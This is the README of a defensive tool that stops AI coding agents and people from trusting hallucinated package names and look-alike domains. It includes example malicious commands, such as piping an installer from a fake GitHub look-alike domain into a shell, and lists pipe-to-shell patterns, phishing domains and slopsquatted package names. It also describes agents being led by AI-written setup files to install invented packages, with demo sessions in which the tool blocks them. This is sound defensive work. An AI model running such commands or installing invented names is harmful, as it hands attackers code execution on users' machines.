# Banshee

**The banshee wails before anyone trusts a name that was never born, or was born yesterday.**

Two attacks hide in a name.

**Names AI invents.** Coding agents run `pip install` and `npm install` on their own, and people paste commands out of AI chats. When the model invents a package name, you install whatever an attacker registered under that name. This is *slopsquatting*:

- 19.7% of package references in 576,000 LLM-generated code samples pointed to packages that did not exist ([USENIX Security 2025](https://www.usenix.org/system/files/usenixsecurity25-spracklen.pdf)). 2026 frontier models still invent 3.6-5.0% ([arXiv 2605.17062](https://arxiv.org/abs/2605.17062)).
- An empty package registered under the invented name `huggingface-cli` got 30,000+ real downloads in three months, and an Alibaba README told people to install it ([Lasso Security](https://www.lasso.security/blog/ai-package-hallucinations)).
- The invented npm name `react-codeshift` spread through 237 repositories via AI-generated agent skills, installed by agents executing their own output ([Cloud Security Alliance](https://labs.cloudsecurityalliance.org/research/csa-research-note-slopsquatting-ai-supply-chain-20260419)).

**Names born yesterday.** A delivery text or a bank mail points to a domain that uses the brand's name without owning it. 10-20% of gTLD names created in 2025 were registered by malicious actors (Interisle, 2026), and newly registered phishing domains live 8.6 days on average (Journal of Cybersecurity, 2026), faster than most blocklists learn about them.

Banshee asks the registry the second before you trust the name: npm and PyPI for packages, RDAP for domains. Verdicts come from registry data and public lists, never from a model, so the guard cannot hallucinate.

### Where Banshee sits

Security is layered. Banshee does not replace the layers you already have; it fills the one nobody covers.

| Threat | Already covered by | Banshee's layer |
| --- | --- | --- |
| Reported phishing pages, including the 86% on shared hosting | Blocklists such as Google Safe Browsing (on by default in Chrome); opt-in OpenPhish list in the Banshee extension | Names no list knows yet: domains born this week or owned by nobody, brand look-alikes, link text that lies |
| Malicious code inside a real package | Package scanners on the lockfile, after install | Before install: names that should not exist at all |
| Packages, installers and links an AI invents | **Nobody** | **Banshee: every place an AI-made name gets trusted** |

### One engine, stitched into eight places

| For | Place | What it guards |
| --- | --- | --- |
| AI agents | Kiro `PreToolUse` hook, MCP server, Kiro Power, CLI | every install command and manifest edit the agent is about to run, and every URL it would pipe into a shell, clone or install from |
| AI agents (v0.4) | [Claude Code and Cursor hooks](integrations/) | the same hook in their protocols |
| Teams (v0.4) | [GitHub Action](#pull-requests-the-github-action-v04) | pull requests that add AI-written setup docs, scripts or Dockerfiles |
| People | Chrome extension ([`extension/`](extension/)) | links in mail and web pages; package names in AI chat answers (ChatGPT, Claude, Gemini) before you copy them; opt-in list of reported phishing (v0.4) |
| People (v0.4) | Phone: the website as an installable share target | share a text message to Banshee on Android; the text stays in the browser |
| Anyone | [Banshee Watch](https://jeonsubb.github.io/banshee/) website | paste a text, a mail, or an AI answer into the Séance |
| Registries (v0.4) | [Pre-claim feed](docs/preclaim.md) | hashes of AI-invented names, so a registry can reserve them before an attacker does |

**Live site:** https://jeonsubb.github.io/banshee/ · **Demo video:** https://youtu.be/FyEp4Rp4AcY

## For agents: the Kiro hook

Banshee is a Kiro `PreToolUse` hook, an MCP server, and a Kiro Power that share one engine. Before a shell command or a manifest edit runs, it extracts every package the agent is about to pull in, checks each one against the live npm and PyPI registries and public popularity datasets, and decides:

| Verdict | Meaning | What the agent sees |
| --- | --- | --- |
| `ALIVE` | Established package | nothing, the call runs |
| `RESTLESS` | Exists, but young, obscure, or deprecated | a warning, the call runs |
| `POSSESSED` | Known slopsquat, placeholder, brand new and unused, or a young lookalike of a popular package | **blocked**, with the cause and the real package |
| `PHANTOM` | Does not exist on the registry | **blocked**, with the closest real package |
| `UNKNOWN` | Registry unreachable or private index | a warning, the call runs (or blocks with `failClosed`) |

Verdicts come from registry data, never from a model, so the guard cannot hallucinate.

When Kiro is blocked, it reads Banshee's message and fixes the command in the same turn:

```
BANSHEE BLOCKED THIS TOOL CALL. Nothing was installed.
- PHANTOM pypi:huggingface-cli: does not exist on PyPI. Known AI-invented name: an empty package under this name got 30,000+ downloads (Lasso Security). Use instead: huggingface_hub
Next step: rewrite the command with the suggested package.
```

### Links in agent commands (v0.3)

Setup notes written by an AI do not only invent packages. They also say `curl https://<somewhere>/install.sh | sh`. Since v0.3 the hook runs the same link judge as the Chrome extension on every URL in a shell command, and decides by what the command does with it:

| The command... | Kind | A look-alike or unregistered domain is |
| --- | --- | --- |
| pipes it into a shell or interpreter (`curl … \| sh`, `bash <(curl …)`, `sh -c "$(curl …)"`, `iwr … \| iex`, also through variables and `curl -o f URL && sh f`) | `exec` | **blocked** (also when it is only RESTLESS but carries a brand name, a look-alike spelling, a raw IP or a shortener) |
| clones it (`git clone`, https, ssh or `git@host:`) | `git` | **blocked** |
| installs from it (`pip install git+https://…`, `npm i https://…tgz`) | `install` | **blocked** |
| only downloads it, or mentions it (`curl -o`, `git commit -m "…"`, heredocs written to files) | `fetch` / `other` | a warning, judged without a network call |

`github.com`, the other top-50k domains and official brand domains (now including developer tools: GitHub, GitLab, Docker, Rust, Node.js, npm, Homebrew, Hugging Face, Ollama, Anthropic, OpenAI, NVIDIA and more) pass without a lookup; local and private hosts are ignored; at most 8 RDAP lookups per command with a 3-second deadline. A domain the user trusts goes in `"allow": ["web:example.top"]` in the **user** config; a cloned repo's own `.banshee.json` cannot allow-list a domain.

```
BANSHEE BLOCKED THIS TOOL CALL. Nothing was run.
- PHANTOM link github-cli-releases.top (curl | sh): uses the GitHub name, but the domain is not theirs. .top is cheap and often abused. Nobody has registered it, so anyone could put an installer there. Official site: github.com
Next step: Get the tool from the official site's own install instructions, do not guess an installer URL on it, or ask the user. ...
```

### Claude Code and Cursor (v0.4)

The hook speaks their protocols too: `banshee hook --format auto` detects Kiro, Claude Code (`PreToolUse`, exit 2 + stderr) and Cursor (`beforeShellExecution`, JSON `permission: deny`). Copy-paste configs: [`integrations/claude-code/settings.json`](integrations/claude-code/settings.json), [`integrations/cursor/hooks.json`](integrations/cursor/hooks.json). Tested with recorded payload fixtures; we did not run Claude Code or Cursor themselves.

### Pull requests: the GitHub Action (v0.4)

AI-written setup docs are trusted by everyone who reads them, people and agents. `banshee ci` scans only the lines a pull request adds (code blocks in Markdown, every line elsewhere), annotates each bad package or look-alike installer, and fails the check:

```yaml
# .github/workflows/banshee.yml
on: pull_request
permissions: { contents: read }
jobs:
  banshee:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { fetch-depth: 0 }
      - uses: Jeonsubb/banshee@v0.4.0
```

`.banshee-ignore` and `.banshee.json` are read from the base branch, so a pull request cannot switch off its own check; protect the workflow file with branch protection.

See it on a real pull request: [#1](https://github.com/Jeonsubb/banshee/pull/1) adds an AI-written `SETUP.md`; the check fails with three annotations (`huggingface-cli`, `react-codeshift`, `github-cli-releases.top`) and `npm install express` passes.

## For people: Banshee for Chrome

The same `core/` engine, in a Manifest V3 extension ([`extension/`](extension/)).

- **Links.** Every link on the page is judged; flagged ones get a red wavy underline and a small ghost. Clicking one opens a full-screen warning with the reasons in plain words and a button to the real site.
- **AI answers.** Code blocks on any page (ChatGPT, Claude, Gemini, docs, READMEs) are scanned for install commands. A bad package gets a banner on the block; copying the block opens the warning with **Copy the fixed command**.

How a link is judged (`core/links.js`, spec in [`.kiro/specs/banshee-links/`](.kiro/specs/banshee-links/)):

| Signal | Example | Weight |
| --- | --- | --- |
| Official domain of a known brand (60 Korean, global and developer brands) | `cjlogistics.com` | ALIVE, no network |
| Top 50,000 domain (Tranco) | `github.com` | ALIVE, no network |
| Link text says one site, `href` goes to another | text `www.cjlogistics.com/track`, link `cjlogistics-delivery.top` | +3 |
| Brand name in a domain the brand does not own | `kbstar-secure-login.top` | +2 |
| Look-alike spelling, or the brand's name under another TLD | `kbsatr`, `kbstar.top` | +2 |
| Punycode, raw IP host | `xn--...`, `http://1.2.3.4/` | +2 |
| Cheap TLD often abused | `.top`, `.xyz`, `.click` | +1 |
| RDAP: registered within 30 / 180 days | | +2 / +1 |
| RDAP: nobody has registered it, plus any impersonation signal | `cjlogistics-delivery.top` | PHANTOM |
| URL shortener | `bit.ly/...` | RESTLESS (destination hidden) |

Score 3 or more is POSSESSED, 1-2 RESTLESS. Domain age is only one signal on purpose: about 7% of domains in active brand-impersonation campaigns were registered within 30 days (Allure Security, 2026), so impersonation signals carry most of the weight.

**Known-bad layer (opt-in, v0.4):** turn on "Also use OpenPhish's list of reported phishing" in the popup and the extension downloads the OpenPhish community feed (personal, non-commercial use) every 12 hours and matches links locally: an exact reported URL blocks; a whole host only when the host itself was reported, never a shared platform or a top-50k domain. Lists older than 72 hours are dropped.

**Privacy:** only domain names and package names leave the browser, to `rdap.org`, `registry.npmjs.org`, `api.npmjs.org` and `pypi.org`. No page content, no full URLs, no history.

The Kiro hook and the CLI also look at URLs in the commands an agent runs (`curl … | sh`, `git clone`, `pip install https://…`). The registrable domain of such a URL (for example `example.com`, never the path or query) is sent to `rdap.org` when the command runs, clones or installs from it, unless the domain is an official brand domain or in the top-50k list. Links the command only downloads, and local and private hosts, are never looked up. The event the hook sends to your own watch server carries the command with tokens, passwords and `Authorization` headers masked.

**Install (developer mode):** clone the repo, open `chrome://extensions`, turn on Developer mode, **Load unpacked**, select `extension/`.

**What we tested and how:** the demo video was recorded with the unpacked extension (Banshee 0.2.0) installed in a Chromium-based browser, on live Gmail and Gemini pages and on [our test page](https://jeonsubb.github.io/banshee/extension/demo/sample.html). Checked by hand: links marked on load, the click on a look-alike link stopped, the code-block banner on a live Gemini answer, the copy interception on a real mouse click on Gemini's copy button, and **Copy the fixed command** (pasting gave `huggingface_hub` and `arangojs`). The CJ delivery mail is a demo we sent to ourselves; `cjlogistics-delivery.top` and `kbstar-secure-login.top` were unregistered (RDAP 404) when we checked on 2026-12-04. For fast iteration during development we ran `content.js` through [`extension/demo-inject.js`](extension/demo-inject.js). `test/extension.test.js` checks the handler and that `extension/core/` matches `core/`.

## Proof: a real Kiro session

[`demo/haunted-repo/`](demo/haunted-repo/) has a `SETUP.md` "written by an AI assistant" that repeats three real AI-invented names. We asked Kiro CLI 3.8 (model `minimax-m2.5`) to "Follow SETUP.md exactly". With the Banshee hook enabled:

| Agent tried | Banshee | Agent then ran |
| --- | --- | --- |
| `.venv/bin/pip install huggingface-cli` | PHANTOM, blocked | `.venv/bin/pip install huggingface_hub` |
| `npm install --no-save arangodb` | POSSESSED, blocked | `npm install --no-save arangojs` |
| `npm install --no-save react-codeshift` | POSSESSED, blocked | `npm install --no-save jscodeshift` |
| writes `requirements.txt` | checked, ALIVE | done |

Three blocks, three self-corrections, no human in the loop. Full transcript: [`docs/kiro-sessions/demo-minimax-m2.5.jsonl`](docs/kiro-sessions/demo-minimax-m2.5.jsonl); the same events drive the replay on the live site. For contrast, `claude-sonnet-5.5` recognised the names on its own ([transcript](docs/kiro-sessions/demo-sonnet-5.5.jsonl)). Banshee is for the runs where the model does not.

**v0.3, links:** [`demo/haunted-installer/`](demo/haunted-installer/) has an AI-written `SETUP.md` that clones a repo from GitHub and then pipes an installer from `github-cli-releases.top` (unregistered) into `sh`. Kiro CLI (`minimax-m2.5`), "Follow SETUP.md exactly":

| Agent tried | Banshee | Agent then did |
| --- | --- | --- |
| `git clone --depth 1 https://github.com/Jeonsubb/banshee tools/banshee` | top domain, no lookup, ran | |
| `curl -fsSL https://github-cli-releases.top/install.sh \| sh` | PHANTOM link, blocked, "Official site: github.com" | read the official GitHub CLI page, downloaded the release from `github.com/cli/cli/releases`, installed it into the workspace, ran `gh --version` |

Transcript: [`docs/kiro-sessions/demo-installer-minimax-m2.5.jsonl`](docs/kiro-sessions/demo-installer-minimax-m2.5.jsonl).

**Without Banshee (v0.4, simulated):** [`demo/without-banshee/`](demo/without-banshee/) runs the same kind of AI-written `SETUP.md` against a one-package npm registry on `127.0.0.1`, whose `react-codeshift` is a simulated slopsquat that only prints what a real one could do. Kiro without the hook installed it and ran it, and the "attack" printed ([transcript](docs/kiro-sessions/demo-unguarded-minimax-m2.5.jsonl)). With the hook, the install was blocked before npm started and Kiro used `jscodeshift` ([transcript](docs/kiro-sessions/demo-guarded-minimax-m2.5.jsonl)).

## Measured

- **Agent commands** ([`eval/agent-commands-eval.mjs`](eval/agent-commands-eval.mjs), the real hook, live registries): 36 official install one-liners (rustup, nvm, Homebrew, Docker, uv, Ollama, Bun, Deno, Poetry, oh-my-zsh, Scoop, NodeSource, git clones from GitHub and GitLab, ...): **0 blocked**, 7 warnings (six ccTLDs such as `.sh` and `.rs` with no RDAP answer, one `.xyz`). 23 look-alike variants: **22 blocked**; the miss is `bun-sh.top`, because Bun is not in the brand list. Median hook time 1 ms for official installers (no lookup), at most 1.3 s.
- **Links on public data** ([`eval/README.md`](eval/README.md)): 0 of 398 real mid-popularity sites blocked. On a live phishing feed, 86% of URLs sit on shared hosting: that is the blocklist layer's job (Chrome's Safe Browsing, or Banshee's opt-in OpenPhish list), not a name check's. On attacker-owned domains the name check alone blocks 1 in 8 and flags 1 in 4.

## Install

**Kiro Power (one click):** Kiro -> Powers -> Add Custom Power -> Import power from GitHub -> `https://github.com/Jeonsubb/banshee/tree/main/power/banshee`. Then ask Kiro to "set up the banshee guard".

**Hook only:** copy [`demo/haunted-repo/.kiro/hooks/banshee-guard.json`](demo/haunted-repo/.kiro/hooks/banshee-guard.json) into your project's `.kiro/hooks/` and point the command at a local clone (`node /path/to/banshee/bin/banshee.js hook`) or the pinned `npx -y github:Jeonsubb/banshee#v0.4.0 hook`.

**CLI:**

```bash
git clone https://github.com/Jeonsubb/banshee && cd banshee
node bin/banshee.js check "pip install huggingface-cli"      # exit 2, PHANTOM
node bin/banshee.js scan package.json
node bin/banshee.js text < ai-answer.md
node bin/banshee.js watch                                    # live view on http://127.0.0.1:4666/web/
```

**MCP (any agent):** `{ "command": "node", "args": ["/path/to/banshee/bin/banshee.js", "mcp"] }` exposes `inspect_packages`, `scan_text` and `inspect_links`.

## Banshee Watch

The web app makes the problem visible: a **Seance** that judges any pasted command, text message, mail, or AI answer (packages and links) live in your browser, the **Graveyard** with the results of our Ghost Census (six models available in Kiro, 24 real developer questions), and **Live Watch**, which wails when a local Kiro agent gets blocked. Sound is synthesized with WebAudio.

## How we built it with Kiro

See [docs/kiro.md](docs/kiro.md). Short version: Google's Elephant-Goldfish Model for the design, three fresh-context Goldfish reviews, a decision-complete Kiro spec, Kiro CLI implementing the spec task by task with hooks running property-based tests after every save, Kiro itself as the model gateway for the Ghost Census, and Banshee guarding Kiro while Kiro built Banshee.

## Repository map

- `core/` isomorphic engine (runs in Node and the browser, zero dependencies): packages (`judge.js`) and links (`links.js`, `domains.js`, `brands.js`)
- `extension/` Chrome extension (MV3); `extension/core/` is a copy made by `scripts/build-extension.mjs`
- `bin/banshee.js` CLI and hook entry; `lib/` hook logic, config, disk cache
- `mcp/` stdio MCP server; `server/` local watch server (SSE)
- `power/banshee/` Kiro Power; `web/` Banshee Watch
- `census/` Ghost Census prompts, runner, analysis, results
- `.kiro/` four specs (`banshee-guardian` for agents, `banshee-links` for people, `banshee-agent-links` for links in agent commands, `banshee-everywhere` for v0.4), a custom agent (`agents/goldfish-critic.json`), steering, hooks; `docs/designs/` and `docs/egm/` design and Goldfish reviews
- `demo/haunted-repo/` and `demo/haunted-installer/` reproduce the blocks in a real Kiro session
- `eval/` accuracy checks on public data and on real install one-liners
- `integrations/` Claude Code and Cursor hook configs; `action.yml` and `lib/ci.js` the GitHub Action; `feed/` the pre-claim feed; `demo/without-banshee/` the simulated attack

## Limits


Names only (no version checks, no malware analysis, no page-content analysis). Popular packages and top domains are trusted, so a hacked popular site is out of scope. Commands hidden in scripts or Makefiles are not parsed, and a script downloaded in one tool call and run in a later one only gets a warning; a PATH shim is the next step. Package index flags (`--index-url`, `--registry`) and abuse of trusted hosts (top-50k domains, shared hosting) are out of scope for the link check. The brand list is small (60) and Korea- and developer-first. Datasets are snapshots from 2026-12-01 (packages) and 2026-12-03 (Tranco). The extension is not on the Chrome Web Store yet. The opt-in OpenPhish list is for personal, non-commercial use under OpenPhish's terms. Claude Code and Cursor support is tested against their documented payloads, not in those apps. The phone share target works on Android browsers that support installable web apps; iOS has no share target for web apps.

## License

MIT. Popularity data: [hugovk/top-pypi-packages](https://github.com/hugovk/top-pypi-packages) and [wooorm/npm-high-impact](https://github.com/wooorm/npm-high-impact). Top domains: [Tranco](https://tranco-list.eu/) (CC BY 4.0). RDAP via [rdap.org](https://rdap.org/). Review personas: [google/elephant-goldfish-model](https://github.com/google/elephant-goldfish-model) (Apache-2.0).
